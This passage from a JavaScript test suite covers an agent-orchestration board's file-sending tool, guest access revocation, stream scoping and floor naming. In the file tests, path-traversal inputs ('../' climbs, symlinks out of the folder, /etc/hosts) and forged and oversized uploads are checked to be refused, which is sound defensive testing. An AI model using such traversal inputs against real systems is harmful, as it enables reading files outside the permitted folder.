    eq((await reg('h-own', [{ channel: 'open-floor', agent: 'odev', cwd: '/o/odev' }, { channel: 'open-floor', agent: 'ofile', cwd: '/o/ofile' }], { files: true })).status, 200, 'the fixture: the owner\'s host runs odev and ofile, and says it sends files');
    eq((await reg('h-old', [{ channel: 'open-floor', agent: 'oold', cwd: '/o/oold' }])).status, 200, 'and an older host runs oold, saying nothing about files');
    const work = async (hostId) => (await (await fetch(`${B}/api/host/work?host_id=${encodeURIComponent(hostId)}&wait=0`, { headers: { 'x-orchestratinator-key': KEY } })).json()).work ?? [];
    await work('h-own'); await work('h-old');
    // An MCP session as odev, as its Claude Code would have.
    const mh = (sid) => ({ 'content-type': 'application/json', accept: 'application/json, text/event-stream', 'x-orchestratinator-key': KEY, 'x-channel': 'open-floor', 'x-agent': 'odev', ...(sid ? { 'mcp-session-id': sid } : {}) });
    const init = await fetch(`${B}/mcp`, { method: 'POST', headers: mh(), body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2025-03-26', capabilities: {}, clientInfo: { name: 't', version: '1' } } }) });
    const sid = init.headers.get('mcp-session-id'); await init.text();
    const call = async (args, id = 2) => {
      const r = await fetch(`${B}/mcp`, { method: 'POST', headers: mh(sid), body: JSON.stringify({ jsonrpc: '2.0', id, method: 'tools/call', params: { name: 'send_file', arguments: args } }) });
      const t = await r.text();
      const line = t.split('\n').find((l) => l.startsWith('data:'));
      const msg = JSON.parse(line ? line.slice(5) : t);
      return JSON.parse(msg.result?.content?.[0]?.text ?? 'null') ?? msg;
    };
    eq((await call({ to: 'nobody', path: '/x' })).code, 'no_recipient', 'to an agent not on the floor: refused in words');
    eq((await call({ to: 'odev', path: '/x' })).code, 'no_recipient', 'to itself: refused');
    const dir = mkdtempSync(join(tmpdir(), 'orch-files-'));
    const file = join(dir, 'report.txt');
    const bytes = 'A REPORT\n'.repeat(5000);
    writeFileSync(file, bytes);
    // The tool waits on odev's host, which this test plays with the host's own code.
    const pending = call({ to: 'ofile', path: 'report.txt', note: 'please review' }, 3);
    let item = null;
    for (let i = 0; i < 40 && !item; i++) { item = (await work('h-own')).find((w) => w.kind === 'send_file'); if (!item) await sleep(100); }
    eq([item?.agent, item?.payload?.path], ['odev', 'report.txt'], 'odev\'s host is asked to read the path odev named, for odev');
    const sent = await UP.sendFile({ url: B, token: KEY, hostId: 'h-own', transfer: item.payload.transfer, path: item.payload.path, cwd: dir });
    eq(sent.ok, true, 'the host reads it, relative to the desk\'s folder, and streams it to the board', JSON.stringify(sent));
    const res = await pending;
    eq([res.sent, res.to, res.name, res.size], [true, 'ofile', 'report.txt', bytes.length], 'the tool answers: sent, to whom, the name and the size');
    const chat = (await work('h-own')).find((w) => w.kind === 'chat' && w.agent === 'ofile');
    assert(chat?.payload?.text?.startsWith('From odev:\n\nA file: report.txt (') && chat.payload.text.endsWith('please review'), 'ofile is sent a message from odev naming the file, with the note', chat?.payload?.text);
    eq([chat?.payload?.attached_by, chat?.payload?.files?.length], ['odev', 1], 'carrying the file, attached by odev');
    const got = await fetch(`${B}/api/host/upload?host_id=h-own&id=${chat.payload.files[0].id}`, { headers: { 'x-orchestratinator-key': KEY } });
    eq(await got.text(), bytes, 'and ofile\'s host fetches the same bytes');
    const listed = UP.withAttachments('From odev:\n\nA file.', ['/u/x/report.txt'], 'odev');
    assert(listed.endsWith('Attached by odev:\n- /u/x/report.txt'), 'the receiving host lists it as attached by odev, not the operator');
    // A file the host cannot send: its words reach the agent that asked.
    const missing = call({ to: 'ofile', path: 'nope.txt' }, 4);
    let item2 = null;
    for (let i = 0; i < 40 && !item2; i++) { item2 = (await work('h-own')).find((w) => w.kind === 'send_file'); if (!item2) await sleep(100); }
    await UP.sendFile({ url: B, token: KEY, hostId: 'h-own', transfer: item2.payload.transfer, path: item2.payload.path, cwd: dir });
    const m = await missing;
    assert(m.sent === false && m.code === 'file' && /nope\.txt does not exist on this computer/.test(m.error) && /Nothing reached ofile/.test(m.error), 'a missing file: the agent is told, in the host\'s words, and nothing reaches the receiver', JSON.stringify(m));
    const folder = call({ to: 'ofile', path: dir }, 5);
    let item3 = null;
    for (let i = 0; i < 40 && !item3; i++) { item3 = (await work('h-own')).find((w) => w.kind === 'send_file'); if (!item3) await sleep(100); }
    await UP.sendFile({ url: B, token: KEY, hostId: 'h-own', transfer: item3.payload.transfer, path: item3.payload.path, cwd: dir });
    assert(/is a folder; send one file/.test((await folder).error ?? ''), 'a folder: refused, one file at a time');
    // Only from the desk's folder or its attachments (QA, PR #66 I4: the
    // host streamed ../outside, an absolute path elsewhere, and /etc/hosts).
    const outside = mkdtempSync(join(tmpdir(), 'orch-outside-'));
    writeFileSync(join(outside, 'secret.txt'), 'NOT YOURS');
    // A file every computer has, outside the folder: Windows has no /etc/hosts.
    const HOSTS = process.platform === 'win32' ? join(process.env.SystemRoot ?? 'C:\\Windows', 'System32', 'drivers', 'etc', 'hosts') : '/etc/hosts';
    // Windows makes a file link only with Developer Mode or as an
    // administrator (EPERM); a folder junction needs neither, so there the
    // link inside the folder is a junction to the outside folder.
    let link = 'link.txt';
    try { symlinkSync(join(outside, 'secret.txt'), join(dir, link)); } catch (err) {
      if (process.platform !== 'win32' || err?.code !== 'EPERM') throw err;
      symlinkSync(outside, join(dir, 'linkdir'), 'junction');
      link = 'linkdir/secret.txt';
    }
    let seq = 20;
    const refusedPath = async (path) => {
      const asked = call({ to: 'ofile', path }, ++seq);
      let it = null;
      for (let i = 0; i < 40 && !it; i++) { it = (await work('h-own')).find((w) => w.kind === 'send_file'); if (!it) await sleep(100); }
      const r = await UP.sendFile({ url: B, token: KEY, hostId: 'h-own', transfer: it.payload.transfer, path: it.payload.path, cwd: dir });
      return [r.error ?? null, (await asked).sent];
    };
    for (const [path, what] of [[join(outside, 'secret.txt'), 'an absolute path outside the folder'], [`../${basename(outside)}/secret.txt`, 'a relative path climbing out of it'], [link, 'a link inside the folder pointing out of it'], [HOSTS, HOSTS]]) {
      const [why, sent] = await refusedPath(path);
      assert(sent === false && /is outside your folder .* so it was not sent/.test(why ?? ''), `${what}: refused in words, and nothing is sent`, JSON.stringify([why, sent]));
    }
    rmSync(outside, { recursive: true, force: true });
    const nothingFor = (await work('h-own')).filter((w) => w.kind === 'chat' && w.agent === 'ofile');
    eq(nothingFor.length, 0, 'and ofile was sent no message for any of them');
    // Another host offering bytes for a transfer still open: refused, and
    // the transfer is still the asked host's to finish.
    const live = call({ to: 'ofile', path: 'report.txt' }, 6);
    let item4 = null;
    for (let i = 0; i < 40 && !item4; i++) { item4 = (await work('h-own')).find((w) => w.kind === 'send_file'); if (!item4) await sleep(100); }
    const wrongHost = await fetch(`${B}/api/host/file?host_id=h-old&transfer=${item4.payload.transfer}&name=forged.txt`, { method: 'POST', headers: { 'x-orchestratinator-key': KEY }, body: 'forged' });
    eq(wrongHost.status, 404, 'bytes for an open transfer from a host the board did not ask are refused');
    await UP.sendFile({ url: B, token: KEY, hostId: 'h-own', transfer: item4.payload.transfer, path: item4.payload.path, cwd: dir });
    eq([(await live).sent, (await live).name], [true, 'report.txt'], 'and the asked host still completes it with the real file');
    // The board's own refusal of a file over the size (QA, PR #113 Low 1;
    // OR-15). A host checks the size before it sends, so this is a host
    // that did not, or a file that grew. Both ways it is found: on the
    // declared length, and at the cap while it streams. The sender reads
    // 413 with its connection not closed under what it is still writing,
    // and the agent that asked is told why in words.
    const tooBig = (transfer, headers) => new Promise((done) => {
      let lost = null, answered = null, stopped = false;
      const chunk = Buffer.alloc(1 << 20);
      const stop = (v) => { if (stopped) return; stopped = true; req.destroy(); done(v); };
      const req = httpRequest(`${B}/api/host/file?host_id=h-own&transfer=${transfer}&name=big.bin`, { method: 'POST', headers: { 'x-orchestratinator-key': KEY, 'content-type': 'application/octet-stream', ...headers } }, (res) => {
        let b = '';
        res.on('data', (c) => { b += c; });
        answered = { status: res.statusCode, connection: res.headers.connection ?? null };
        setTimeout(() => stop({ ...answered, code: (() => { try { return JSON.parse(b).code; } catch { return null; } })(), lost }), 600);
      });
      req.on('error', (e) => { lost ??= e.code ?? 'error'; if (!answered) stop({ status: 'no answer', lost }); });
      req.on('close', () => { lost ??= 'closed'; });
      const pump = () => { while (!stopped && !req.destroyed && req.write(chunk)); if (!stopped && !req.destroyed) req.once('drain', pump); };
      pump();
      setTimeout(() => stop({ status: 'no answer in 60 s', lost }), 60000).unref();
    });
    const CAP_MB = 100;
    for (const [headers, how, n] of [[{ 'content-length': String(CAP_MB * 1048576 * 1000) }, 'on its declared length', 8], [{}, 'at the cap while it streams', 9]]) {
      const big = call({ to: 'ofile', path: 'report.txt' }, n);
      let it = null;
      for (let i = 0; i < 40 && !it; i++) { it = (await work('h-own')).find((w) => w.kind === 'send_file'); if (!it) await sleep(100); }
      eq(await tooBig(it.payload.transfer, headers), { status: 413, connection: 'keep-alive', code: 'too_large', lost: null },
        `a file over the size from the asked host, found ${how}: 413, and its connection is not closed under what it is still sending`);
      const told = await big;
      eq([told.sent, told.code, told.error], [false, 'file', `The file is larger than ${CAP_MB} MB, the most one send can carry.`], 'and the agent that asked is told the size one send carries');
      eq((await work('h-own')).filter((w) => w.kind === 'chat' && w.agent === 'ofile').length, 0, 'and nothing reaches the receiver');
    }
    // And a sender that never stops is ended (QA, PR #113 Low 2): what is
    // left of a refused body runs out for ten seconds (RUN_OUT_MS in
    // src/uploads.js) and no longer. Nothing read that before: an hour in
    // its place left every suite green. Here and not in test/floor.mjs,
    // whose board ends any request at 8 s (ORCH_REQUEST_MS). The number is
    // written out, so a changed constant cannot move the row with it. The
    // sender writes the whole time: a silent one is ended sooner, by Node's
    // own keep-alive.
    const RUN_OUT = 10000;
    const ended = await new Promise((done) => {
      let t0 = null, timer = null, said = false;
      const say = (v) => { if (said) return; said = true; clearInterval(timer); req.destroy(); done(v); };
      const req = httpRequest(`${B}/api/floor/upload?name=endless.bin`, { method: 'POST', headers: { ...hdr(owner()), 'content-type': 'application/octet-stream', 'content-length': String(CAP_MB * 1048576 * 1000) } }, (res) => {
        res.resume();
        if (res.statusCode !== 413) return say(`answered ${res.statusCode}`);
        t0 = Date.now();
        setTimeout(() => say('still open'), RUN_OUT + 8000).unref();
      });
      const gone = () => say(t0 == null ? 'no answer' : Date.now() - t0);
      req.on('error', gone);
      req.on('close', gone);
      timer = setInterval(() => { if (!req.destroyed) req.write(Buffer.alloc(65536)); }, 20);
    });
    assert(typeof ended === 'number' && ended >= RUN_OUT - 1500 && ended <= RUN_OUT + 8000, 'a sender that never stops is ended when the run-out is over, about ten seconds after its 413', JSON.stringify(ended));
    // To an agent that has left (QA's 0.19.11 list): its name is still on
    // the floor's record, and nothing is asked of the sender's host.
    const said = await fetch(`${B}/api/host/events`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-orchestratinator-key': KEY }, body: JSON.stringify({ host_id: 'h-own', events: [{ channel: 'open-floor', agent: 'ofile', type: 'unbound' }] }) });
    eq([said.status, (await reg('h-own', [{ channel: 'open-floor', agent: 'odev', cwd: '/o/odev' }], { files: true })).status], [200, 200], 'the fixture: ofile leaves, and its host names it no more');
    await work('h-own');   // what ofile was sent before it left
    const left = await call({ to: 'ofile', path: 'report.txt' }, 7);
    const asked = (await work('h-own')).filter((w) => w.kind === 'send_file' || w.agent === 'ofile');
    eq([left.sent, left.code, /^ofile cannot take a file right now: \S/.test(left.error ?? ''), asked.length], [false, 'recipient_offline', true, 0], 'to an agent that has left: refused in words at once, and the sender\'s host is asked for nothing', JSON.stringify(left));
    // oold's host never said it sends files.
    const mo = (sid2) => ({ ...mh(sid2), 'x-agent': 'oold' });
    const i2 = await fetch(`${B}/mcp`, { method: 'POST', headers: mo(), body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2025-03-26', capabilities: {}, clientInfo: { name: 't', version: '1' } } }) });
    const sid2 = i2.headers.get('mcp-session-id'); await i2.text();
    const r2 = await fetch(`${B}/mcp`, { method: 'POST', headers: mo(sid2), body: JSON.stringify({ jsonrpc: '2.0', id: 2, method: 'tools/call', params: { name: 'send_file', arguments: { to: 'ofile', path: '/x' } } }) });
    const t2 = await r2.text(); const l2 = t2.split('\n').find((l) => l.startsWith('data:'));
    eq(JSON.parse(JSON.parse(l2 ? l2.slice(5) : t2).result.content[0].text).code, 'host_no_files', 'from a desk whose host predates files: refused, saying to update it');
    rmSync(dir, { recursive: true, force: true });
  }

  console.log('\nM2: a card revoked or a building unshared ends the guest\'s desks at once (v6)');
  {
    const access = async (body, p) => json(await fetch(`${B}/api/relay/access`, { method: 'POST', headers: { 'content-type': 'application/json', ...hdr(p) }, body: JSON.stringify(body) }));
    // The walk's leftover: a guest's desk no host of it runs, kept live only
    // by its own window's hook session (desktop-dev, 4448).
    const hook = (ev) => fetch(`${B}/api/ingest`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-orchestratinator-key': KEY, ...sign(guest()), 'x-channel': 'open-floor', 'x-agent': 'ghost' },
      body: JSON.stringify({ channel: 'open-floor', agent: 'ghost', session_id: 's-ghost', cwd: '/g/ghost', hook_event_name: ev }) });
    eq([(await hook('SessionStart')).status, (await hook('UserPromptSubmit')).status], [200, 200], 'the fixture: the guest\'s window reports a desk, ghost, with no host');
    const ghostLive = async () => (await (await fetch(`${B}/api/floor`)).json()).channels.find((c) => c.channel === 'open-floor').desks.find((d) => d.agent === 'ghost');
    eq([(await ghostLive())?.live, (await ghostLive())?.hosted ?? null], [true, null], 'the fixture: ghost reads live, run by no host');
    eq((await access({ op: 'op_g', buildings: [] }, guest())).body?.code, 'relay_role', 'a guest cannot change its own access');
    eq((await access({ op: 'op_g', buildings: [shared] }, owner())).body?.dropped, [], 'still holding the shared building: nothing leaves');
    // A pause (the owner's subscription lapsed): the guest's desks go offline
    // where they stand, and come back with the guest's host after a renewal
    // (desktop-dev's M3 walk, note a).
    const floorDesk = async (ag) => (await (await fetch(`${B}/api/floor`)).json()).channels.find((c) => c.channel === 'open-floor').desks.find((d) => d.agent === ag);
    // 0.19.8, G4: a meeting the guest's app held as it quit (held_op), and
    // one the owner's app held. To the owner the guest's is boxed until a
    // click (`held_other`), waiting for the guest's app to reopen it.
    const room = async (p) => (await json(await post(B, '/api/floor/meeting', { channel: 'open-floor', agents: [], empty: true }, hdr(p)))).body?.room?.id;
    const hold = async (id, p) => (await json(await post(B, '/api/floor/meeting/hold', { id }, hdr(p)))).body?.held;
    const [gRoom, oRoom] = [await room(guest()), await room(owner())];
    eq([await hold(gRoom, guest()), await hold(oRoom, owner())], [true, true], 'the fixture: a meeting held by the guest\'s app, and one by the owner\'s');
    const heldAs = async (id) => { const m = (await (await fetch(`${B}/api/floor`)).json()).meetings.find((x) => x.id === id); return m ? [!!m.held, !!m.held_other] : null; };
    eq([await heldAs(gRoom), await heldAs(oRoom)], [[false, true], [true, false]], 'the fixture: to the owner, the guest\'s held meeting is boxed for a click, and its own is held');
    const pause = await access({ op: 'op_g', buildings: [], paused: true }, owner());
    eq(await heldAs(gRoom), [false, true], 'paused, the guest\'s held meeting stays held for its app to come back to');
    eq([pause.status, pause.body.paused?.map((d) => d.agent).includes('gdev'), pause.body.dropped], [200, true, undefined], 'paused: the guest\'s desks are listed as paused, not dropped');
    const pd = await floorDesk('gdev');
    eq([pd?.hosted?.host_id, pd?.hosted?.live], ['op_g~mac', false], 'gdev keeps its seat and host, offline');
    eq((await json(await fetch(`${B}/api/floor/desk`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ host_id: 'h-own', path: '/o/x', channel: 'open-floor', agent: 'gdev' }) }))).body?.code, 'desk_not_yours', 'and its name stays the guest\'s while paused');
    const back = await fetch(`${B}/api/host/register`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-orchestratinator-key': KEY, ...sign(guest()) }, body: JSON.stringify({ host_id: 'op_g~mac', name: 'gails-mac', protocol: JSON.parse(readFileSync('package.json', 'utf8')).protocol, files: true, desks: [{ channel: 'open-floor', agent: 'gdev', cwd: '/g/gdev' }] }) });
    eq(back.status, 200, 'after a renewal, the guest\'s host registers again');
    eq((await floorDesk('gdev'))?.hosted?.live, true, 'and gdev is back, live, without being taken again');
    const gone = await access({ op: 'op_g', buildings: [] }, owner());
    eq([gone.status, gone.body.dropped.map((d) => d.agent).sort(), gone.body.hosts_offline], [200, ['gdev', 'ghost', 'gnew', 'newcomer', 'reuse'], ['op_g~mac']], 'no card left: its desks leave the floor (the hosted one, and those it was known by with no host) and its host goes offline');
    eq((await ghostLive())?.live ?? false, false, 'ghost no longer reads live: its sessions are ended');
    eq([await heldAs(gRoom), await heldAs(oRoom)], [[false, false], [true, false]], 'its access ended, the meeting its app held is no longer boxed for a click; the owner\'s own stays held');
    for (const id of [gRoom, oRoom]) await post(B, '/api/floor/meeting/end', { id, final: true });
    const own = await json(await fetch(`${B}/api/floor/desk`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ host_id: 'h-own', path: '/o/ghost', channel: 'open-floor', agent: 'ghost' }) }));
    assert(own.body?.code !== 'desk_not_yours', 'and its name is free again: a take of it is no longer refused as the guest\'s (the M3 walk, b)', JSON.stringify(own.body));
    const f = await (await fetch(`${B}/api/floor`)).json();
    eq(f.channels.find((c) => c.channel === 'open-floor').desks.find((d) => d.agent === 'gdev')?.hosted ?? null, null, 'the owner\'s floor no longer shows the guest\'s desk as hosted');
    const gd = f.channels.find((c) => c.channel === 'open-floor').desks.find((d) => d.agent === 'gdev');
    eq(gd ? gd.live : false, false, 'and not as live either: its board connection is closed and its agent row retired');
    eq(f.channels.find((c) => c.channel === 'open-floor').desks.filter((d) => /gnew/.test(d.agent) && d.live).map((d) => d.agent), [], 'nor is any gnew, the one that connected padded with an NBSP included (QA, PR #67 N3)');
    const st = await (await fetch(`${B}/api/state`)).json();
    const ag = st.channels.find((c) => c.channel === 'open-floor');
    assert(!ag.agents.some((a) => a.agent === 'gdev') && ag.retired_agents.some((a) => a.agent === 'gdev'), 'the board lists gdev as retired, not as an agent on the floor');
    assert(f.channels.find((c) => c.channel === 'open-floor').desks.find((d) => d.agent === 'odev')?.hosted?.host_id === 'h-own', 'and the owner\'s own desk is untouched');
    const hostsNow = Object.fromEntries(f.hosts.map((h) => [h.host_id, h.live]));
    eq([hostsNow['op_g~mac'], hostsNow['h-own']], [false, true], 'the guest\'s host reads offline at once, the owner\'s live');
    const row = (await (await fetch(`${B}/api/activity?limit=50`)).json()).rows.find((r) => r.kind === 'admin.relay.access');
    eq(row?.actor, 'Chris (remote)', 'the audit row says it, as the owner\'s');
  }

  // QA's reader F1 (0.17.5 round): a stream is scoped when it opens, so a
  // card shrunk later kept carrying the removed floor's events to the
  // guest's open stream. A shrink or a revoke ends the op's streams on
  // floors it no longer opens; the page's EventSource opens again, signed
  // with the card as it is now.
  console.log('\nM2: a card shrunk or revoked ends the guest\'s open streams on the floors it left');
  {
    const vault = (await json(await post(B, '/api/admin/building/create', { name: 'Vault' }))).body.id;
    await floor(B, 'vault-floor');
    await post(B, '/api/admin/floor/building', { channel: 'vault-floor', building: vault });
    const stg = (over = {}) => guest({ op: 'op_st', name: 'Stu', buildings: [shared, vault], ...over });
    const access = async (op, buildings) => json(await fetch(`${B}/api/relay/access`, { method: 'POST', headers: { 'content-type': 'application/json', ...hdr(owner()) }, body: JSON.stringify({ op, buildings }) }));
    // An event on a desk with no host: the hook's compaction start and end each publish one.
    const poke = (ch) => fetch(`${B}/api/ingest`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-orchestratinator-key': KEY, 'x-channel': ch, 'x-agent': 'sdev' },
      body: JSON.stringify({ channel: ch, agent: 'sdev', session_id: `s-sdev-${ch}`, cwd: `/o/${ch}`, hook_event_name: 'PreCompact', trigger: 'manual' }) });
    const stream = async (p, ch) => {
      const ctl = new AbortController();
      const r = await fetch(`${B}/api/floor/stream?desks=${encodeURIComponent(JSON.stringify([[ch, 'sdev']]))}`, { headers: hdr(p), signal: ctl.signal });
      const s = { status: r.status, events: [], ended: false, close: () => ctl.abort() };
      if (!/event-stream/.test(r.headers.get('content-type') ?? '')) { s.code = (await r.json().catch(() => null))?.code; s.ended = true; return s; }
      (async () => {
        const rd = r.body.getReader(); const dec = new TextDecoder(); let buf = '';
        try {
          for (;;) {
            const { value, done } = await rd.read(); if (done) break;
            buf += dec.decode(value, { stream: true });
            for (let i; (i = buf.indexOf('\n\n')) >= 0;) { const blk = buf.slice(0, i); buf = buf.slice(i + 2); const d = blk.split('\n').find((l) => l.startsWith('data: ')); if (d) s.events.push(JSON.parse(d.slice(6))); }
          }
        } catch { /* aborted */ }
        s.ended = true;
      })();
      return s;
    };
    const settle = () => sleep(300);
    await poke('vault-floor'); await poke('open-floor');
    let a = await stream(stg(), 'vault-floor');
    const b = await stream(stg(), 'open-floor');
    eq([a.status, b.status], [200, 200], 'the fixture: the guest opens a stream on a vault floor and one on the shared floor');
    await poke('vault-floor'); await poke('open-floor'); await settle();
    eq([a.events.length > 0, b.events.length > 0], [true, true], 'the fixture: both carry the desk\'s events');
    const shrink = await access('op_st', [shared]);
    eq(shrink.body?.streams_ended, 1, 'the card shrinks to the shared building: one stream ended');
    await settle();
    const seenA = a.events.length, seenB = b.events.length;
    await poke('vault-floor'); await poke('open-floor'); await settle();
    eq([a.ended, a.events.length], [true, seenA], 'the vault stream has ended, and the vault floor\'s next event never reaches it');
    eq([b.ended, b.events.length > seenB], [false, true], 'the shared floor\'s stream is untouched and still carries events');
    const again = await stream(stg({ buildings: [shared] }), 'vault-floor');
    eq([again.status, again.code], [403, 'relay_guest_scope'], 'a new stream on the vault floor, signed with the shrunk card: refused');
    eq((await access('op_st', [shared, vault])).status, 200, 'the fixture: the vault is shared again');
    a = await stream(stg(), 'vault-floor');
    await settle(); const n = a.events.length; await poke('vault-floor'); await settle();
    eq([a.status, a.events.length > n], [200, true], 'shrunk then grown again: a new stream on the vault floor works');
    const revoke = await access('op_st', []);
    eq(revoke.body?.streams_ended, 2, 'a revoke ends both of the guest\'s streams');
    await settle();
    const ra = a.events.length, rb = b.events.length;
    await poke('vault-floor'); await poke('open-floor'); await settle();
    eq([a.ended, b.ended, a.events.length, b.events.length], [true, true, ra, rb], 'and no later event reaches either');
    await sleep(5);
    const back = await stream(stg(), 'open-floor');
    await settle(); const m = back.events.length; await poke('open-floor'); await settle();
    eq([back.status, back.events.length > m], [200, true], 'revoked then joined again: a new stream works');
    const other = await stream(guest({ buildings: [shared] }), 'open-floor');
    eq((await access('op_st', [])).body?.streams_ended, 1, 'another guest\'s stream is not the cut op\'s: only op_st\'s own ends');
    await settle();
    eq(other.ended, false, 'and the other guest\'s stream stays open');
    for (const s of [a, b, back, other]) s.close();
  }

  console.log('\nM2: a room holding two operators\' agents names both operators');
  {
    const { roomNoticeText } = await import('../src/floor.js');
    const one = roomNoticeText('enter', ['bo'], []);
    assert(/with bo and the operator\./.test(one), 'one operator: as it always read');
    const two = roomNoticeText('enter', ['desk-ask'], ['Owner Walk', 'Guest Walk']);
    assert(/with desk-ask and their operators, Owner Walk and Guest Walk\./.test(two) && /either operator sends/.test(two), 'two: "their operators, Owner Walk and Guest Walk"', two);
    assert(/The operators' messages/.test(roomNoticeText('leave', [], ['Gail', 'Chris'])), 'and the way back out says operators');
    const src = source('src/floor.js');
    assert(src.includes("roomNoticeText(n.kind, n.others, n.kind === 'enter' ? operatorsIn(n.channel, n.room) : operatorsOfDesk(n.channel, n.agent), { lead, me: n.agent, name: (a) => store.agentLabel?.(a) ?? a })"), 'the board hands the room\'s operators to the note');
  }

  // The permission route's own check (promptAnswerable) is a backstop: on
  // the server the relay's scope refuses another operator's desk first
  // (OWN_ROUTES), so no request through it reaches this line (QA's D4,
  // 0.17.5). Pinned here on the floor router mounted alone, with a relayed
  // identity set by hand and no scope in front.
  console.log('\nM2: a floor named in other capitals is that floor (0.19.9, G3)');
  {
    await floor(B, 'casefold');
    await floor(B, 'casehid');
    await post(B, '/api/admin/floor/building', { channel: 'casefold', building: shared });
    const cas = () => guest({ op: 'op_case', name: 'Cas' });
    const floors = async () => (await (await fetch(`${B}/api/floor`)).json()).channels.map((c) => c.channel).filter((c) => /^case/i.test(c)).sort();
    const two = ['casefold', 'casehid'];
    eq(await floors(), two, 'the fixture: a floor in the shared building and one outside it');
    const connect = async (channel, agent, p) => {
      const h = { 'content-type': 'application/json', accept: 'application/json, text/event-stream', 'x-orchestratinator-key': KEY, 'x-channel': channel, 'x-agent': agent, ...(p ? sign(p) : {}) };
      const r = await fetch(`${B}/mcp`, { method: 'POST', headers: h, body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2025-03-26', capabilities: {}, clientInfo: { name: 't', version: '1' } } }) });
      const sid = r.headers.get('mcp-session-id');
      const text = await r.text();
      const call = async (name, args) => (await fetch(`${B}/mcp`, { method: 'POST', headers: { ...h, ...(p ? sign({ ...p, iat: Date.now() }) : {}), 'mcp-session-id': sid }, body: JSON.stringify({ jsonrpc: '2.0', id: 2, method: 'tools/call', params: { name, arguments: args } }) })).text();
      return { status: r.status, text, call };
    };
    const gm = await connect('CaseFold', 'cm', cas());
    eq(gm.status, 200, 'a guest\'s binding in other capitals connects');
    await gm.call('send_message', { channel: 'CASEFOLD', body: 'hi' });
    eq(await floors(), two, 'and neither its connection nor a tool call naming the floor makes a second floor');
    const hid = await connect('CaseHid', 'cm', cas());
    assert(hid.status === 503 && hid.text.includes('relay_guest_scope'), `in other capitals a floor outside the guest's card is still outside it (${hid.status} ${hid.text.slice(0, 80)})`);
    const own = await connect('casefold', 'co');
    await own.call('send_message', { channel: 'CaseHid', body: 'over' });
    eq(await floors(), two, 'a tool call naming another floor in other capitals reaches that floor');
    await post(B, '/api/ingest', { channel: 'CaseFold', agent: 'hk', event: 'Stop', session_id: 's-hk' }, { 'x-orchestratinator-key': KEY });
    eq(await floors(), two, 'a hook\'s body too');

    const protocol = JSON.parse(readFileSync('package.json', 'utf8')).protocol;
    const reg = async (hostId, desks, more = {}, p) => json(await post(B, '/api/host/register', { host_id: hostId, name: hostId, protocol, desks, ...more }, { 'x-orchestratinator-key': KEY, ...(p ? sign(p) : {}) }));
    const work = async (hostId, p) => (await json(await fetch(`${B}/api/host/work?host_id=${encodeURIComponent(hostId)}&wait=0`, { headers: { 'x-orchestratinator-key': KEY, ...(p ? sign(p) : {}) } }))).body?.work ?? [];
    const desks = [{ channel: 'CaseFold', agent: 'cd', cwd: '/c/cd' }];
    const r = await reg('op_case~mac', desks, { renames: true }, cas());
    eq([r.status, r.body?.desks?.map((d) => d.channel)], [200, ['casefold']], 'a host\'s desk in other capitals is filed on the floor the board has');
    eq(await floors(), two, 'with no second floor');
    eq((await work('op_case~mac', cas())).map((w) => [w.kind, w.channel, w.agent, w.payload?.to]), [['rename', 'CaseFold', 'cd', { channel: 'casefold', agent: 'cd' }]], 'and the host is told that spelling, with a rename\'s work');
    await reg('op_case~mac', desks, { renames: true }, cas());
    eq(await work('op_case~mac', cas()), [], 'once, however often it registers again');
    await post(B, '/api/host/events', { host_id: 'op_case~mac', events: [{ type: 'session', channel: 'CaseFold', agent: 'cd', session_id: 's-cd' }] }, { 'x-orchestratinator-key': KEY, ...sign(cas()) });
    eq(await floors(), two, 'its events in the meantime reach the same desk');
    const old = await reg('h-caseold', [{ channel: 'CASEHID', agent: 'old', cwd: '/o/old' }]);
    eq(old.body?.desks?.map((d) => d.channel), ['CASEHID'], 'a host from before renames keeps its own spelling: it could not be told another');
  }

  console.log('\nM2: a guest seats a folder bound to its own board (0.19.9, G1)');
  {
    const casey = () => guest({ op: 'op_seat', name: 'Sia' });
    const protocol = JSON.parse(readFileSync('package.json', 'utf8')).protocol;
    const AWAY = 'http://127.0.0.1:6724';
    const hostReg = async (hostId, folders, p) => json(await post(B, '/api/host/register', { host_id: hostId, name: hostId, protocol, desks: [], seats: true, renames: true, release: true, roots: ['/s'], folders }, { 'x-orchestratinator-key': KEY, ...(p ? sign(p) : {}) }));
    const work = async (hostId, p) => (await json(await fetch(`${B}/api/host/work?host_id=${encodeURIComponent(hostId)}&wait=0`, { headers: { 'x-orchestratinator-key': KEY, ...(p ? sign(p) : {}) } }))).body?.work ?? [];
    const bound = (path, agent) => ({ path, name: agent, bound: { channel: 'my-floor', agent, scope: 'local', board: AWAY }, other_board: AWAY });
    eq((await hostReg('op_seat~mac', [bound('/s/solo', 'solo'), bound('/s/odev', 'odev')], casey())).status, 200, 'the fixture: the guest\'s host shows two folders bound to the guest\'s own board');
    await hostReg('h-seatown', [{ path: '/s/x', name: 'x', bound: { channel: 'my-floor', agent: 'x', scope: 'local', board: AWAY }, other_board: AWAY }]);
    const take = async (body, p) => json(await post(B, '/api/floor/desk', body, p ? hdr(p) : {}));
    const own = await take({ host_id: 'h-seatown', path: '/s/x', channel: 'open-floor', agent: 'x', seat: true });
    eq([own.status, own.body?.code], [409, 'other_board'], 'the owner is refused it as before');
    const r = await take({ host_id: 'op_seat~mac', path: '/s/solo', channel: 'open-floor', agent: 'solo', seat: true }, casey());
    eq([r.status, r.body?.mode, r.body?.agent], [200, 'seat', 'solo'], 'a guest seats it, under the agent\'s name, naming no release');
    eq((await work('op_seat~mac', casey())).map((w) => [w.kind, w.agent, w.payload?.beside]), [['seat', 'solo', null]], 'and its host is asked for a seat, beside no desk of this board\'s');
    // Its host refusing it, as sit() says it with no desk beside (0.19.10
    // K2): on the seat's own names, which have no row here, so the line is
    // dropped, and before this the guest's dialog read only its timeout.
    const takeOf = async (agent) => (await json(await fetch(`${B}/api/floor/take?host_id=op_seat~mac&channel=open-floor&agent=${agent}`, { headers: hdr(casey()) }))).body?.take ?? null;
